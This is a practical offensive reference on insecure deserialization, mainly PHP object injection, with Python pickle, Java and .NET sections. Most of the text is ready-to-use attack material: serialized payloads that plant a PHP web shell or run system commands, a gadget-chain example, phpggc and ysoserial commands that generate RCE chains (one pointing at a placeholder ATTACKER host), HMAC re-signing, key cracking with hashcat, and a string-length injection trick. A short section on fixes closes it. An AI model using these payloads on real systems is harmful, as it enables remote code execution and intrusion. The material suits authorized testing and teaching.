---
title: Insecure deserialization — Reference
brand: Insecure <span>deserialization</span>
tagline: Deserialization reference · PHP object injection, by what the code does with your object
sub: The application rebuilds whatever you describe. Describe something it did not expect
---
A practical reference for **insecure deserialization**, centred on PHP's `unserialize()`, with
the fingerprints of the other languages at the end. Use only on systems you are authorized to
test.

# Workflow

```
1. Spot the blob: a cookie, a hidden field, a parameter, an API field, a file.
2. Decode it and read it. What class is it, what properties does it have?
3. Change a value. Change a type. Does the application notice?
4. Which classes exist on the other side, and which of their methods run by themselves?
5. Follow each of those methods: what does it call, on what, with which of your properties?
6. Signed or encrypted? Look for the key, or for something that signs for you.
```

# Recognising it

| It starts with | It is |
|---|---|
| `O:4:"User":2:{` · `a:2:{i:0;s:` · base64 `Tzo` `YTo` | PHP `serialize()` |
| `rO0AB` (base64) · `ac ed 00 05` (hex) | Java `ObjectOutputStream` |
| `gASV` · `gAN` · `KGRw` (base64) · `\x80\x04` | Python `pickle` |
| `AAEAAAD/////` · `__VIEWSTATE` | .NET `BinaryFormatter` / ViewState |
| `BAh` (base64) · `\x04\x08` | Ruby `Marshal` |
| `{"$type":"…"}` · `{"@class":"…"}` | JSON with type names (Json.NET, Jackson) |

A test that breaks nothing: ask for a class that cannot exist and read the error.

# Reading and changing {#reading-and-changing}

```
O:6:"Ticket":3:{s:5:"owner";s:5:"guest";s:3:"box";i:7;s:3:"vip";b:0;}
```

| Piece | Means |
|---|---|
| `O:6:"Ticket":3:{…}` | an object, class name of 6 bytes, 3 properties |
| `s:5:"guest";` | a string of 5 **bytes** |
| `i:7;` `d:1.5;` `b:1;` `N;` | integer, float, boolean, null |
| `a:2:{i:0;s:1:"a";i:1;s:1:"b";}` | an array: key, value, key, value |
| `R:2;` `r:2;` | a reference to the 2nd value written (the outer object is number 1) |
| `s:7:"\0*\0name";` | a protected property · `s:12:"\0Ticket\0name";` a private one |

```bash
echo "$TICKET" | base64 --decode                               # read
printf '%s' 'O:6:"Ticket":…' | base64 | tr -d '\n'          # write
```

Things to try before any gadget: flip a boolean, change an id or a role, change a **type**
(`b:1;` equals any non-empty string under `==`, `i:0;` equals `"0"` and `null`), point one
property at another with `R:n;`.

# Magic methods {#magic-methods}

The methods PHP calls by itself. They are where an object you sent starts running code.

| Method | Runs when |
|---|---|
| `__wakeup()` · `__unserialize()` | inside `unserialize()`, as soon as the object is built |
| `__destruct()` | when the object is destroyed: end of the request, or as soon as nothing refers to it |
| `__toString()` | the object is used as text: `echo`, `.`, `in_array`, `strlen`, a file name |
| `__call()` · `__callStatic()` | a method that does not exist is called on it |
| `__get()` · `__set()` · `__isset()` | a property that does not exist is read, written or tested |
| `__invoke()` | the object is called like a function |

The object does not need to be of the class the application expects. It is built, and its
magic methods run, before the application has a chance to look at it.

What to look for inside those methods:

```
file_put_contents($this->a, $this->b)      write a file: a web shell
file_get_contents($this->a)  include       read a file, or run one
unlink($this->a)                           delete a file
($this->a)($this->b)   call_user_func      any function: system, passthru, file_put_contents
eval  system  exec  shell_exec  popen      directly
$this->a->method()                         the next link of a chain
```

```
O:7:"Receipt":2:{s:4:"book";s:12:"public/x.php";s:4:"line";s:26:"<?php system($_GET[0]); ?>";}
O:4:"Bell":3:{s:4:"tune";s:6:"system";s:5:"words";s:2:"id";s:5:"sound";s:0:"";}
```

# Chains {#chains}

When no magic method is dangerous alone, connect them: a method that runs by itself calls a
method on a property, and you choose which class that property is.

```
Hanger::__destruct()      →  $this->holds->describe()
Brush::describe()         →  ($this->stroke)($this->cloth)

O:6:"Hanger":1:{s:5:"holds";O:5:"Brush":2:{s:6:"stroke";s:6:"system";s:5:"cloth";s:2:"id";}}
```

Work backwards: list every dangerous call (the sinks), then every method that reaches one
with properties as arguments, then a magic method that calls a method of that name.

With a framework on the other side the chains are already written:

```bash
phpggc -l                                  # every known chain, by framework and version
phpggc -l laravel
phpggc Monolog/RCE1 system id -b           # -b base64, -u URL-encoded, -j JSON
phpggc --fast-destruct Guzzle/FW1 /var/www/html/shell.php ./shell.php
```

# Signed or encrypted {#signed}

```bash
P='O:5:"Stamp":…'
printf '%s.%s' "$(printf '%s' "$P" | base64 | tr -d '\n')" "$(printf '%s' "$P" | openssl dgst -sha256 -hmac 'KEY' -r | cut -d' ' -f1)"
```

| Where the key comes from | |
|---|---|
| the sample configuration, never changed | installation notes, the project's repository, `config.sample.php`, `.env.example` |
| leaked | `.env`, a backup, an exposed `.git`, an error page, `phpinfo()` |
| a framework's own | Laravel `APP_KEY`, Symfony `APP_SECRET`, ASP.NET `machineKey` |
| weak | a word from a list: `hashcat -m 1450` for HMAC-SHA256 |

No key? Look for a place where the application signs something you control.

# Changed after serialize {#after-serialize}

`serialize()` writes the length of every string. If the text is changed afterwards (a word
removed, a character doubled, an encoding fixed), lengths and contents no longer agree, and
the reader goes by the lengths.

```
serialize:   O:6:"Ticket":2:{s:5:"owner";s:21:"furfurfurfurfurfurfur";s:4:"coat";s:38:"xx";s:4:"coat";s:1:"c";s:3:"vip";b:1;}";}
remove fur:  O:6:"Ticket":2:{s:5:"owner";s:21:"";s:4:"coat";s:38:"xx";s:4:"coat";s:1:"c";s:3:"vip";b:1;}";}
                                              └──── 21 bytes ────┘└────── read as structure ──────┘
```

- **The filter removes text** (the string gets shorter): the field swallows what follows it.
  Put the removed word in one field until the swallowed bytes reach into the next field, and
  write the rest of the object in that next field.
- **The filter adds text** (the string gets longer): the field ends early. Close it yourself
  and write the rest of the object in the same field: each added byte is one byte of yours
  pushed out of the string.
- Count bytes, not characters. Pad with a letter or two until the numbers divide.
- What you write there can be an object, not only values.
- Anything after the closing `}` is ignored.

# PHP sessions and phar

```
session.serialize_handler = php            name|s:5:"guest";        the other handler: php_serialize  a:1:{…}
```

Two pages that use different handlers read each other's session files differently: a `|` in a
value starts an object. Session files themselves are unserialized: with a file write or an
upload into the session folder, the file is the payload.

Before PHP 8.0, any file function on a `phar://` path unserialized the archive's metadata
(`file_exists('phar://upload.jpg')`). From 8.0 on it does not happen by itself.

# Other languages

```python
import pickle, base64, os
class P:
    def __reduce__(self): return (os.system, ("id",))
print(base64.b64encode(pickle.dumps(P())).decode())            # Python: pickle runs code by design
```

```bash
java -jar ysoserial.jar CommonsCollections6 'id' | base64 -w0   # Java: the chain has to be on the classpath
java -jar ysoserial.jar URLDNS http://ATTACKER/                 # a DNS lookup proves it without any library
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "whoami"     # .NET
```

# Reporting and fixing

- Show the smallest proof: a class that does not exist, then one harmless command.
- Do not unserialize what the client can touch. Use JSON, and build your objects yourself.
- If you must: `unserialize($data, ['allowed_classes' => false])`, or a short list of classes.
- Sign before anything else and check before anything else, with a key that is yours.
- Never change a serialized string. Filter the values first, serialize last.
- Compare with `===`.
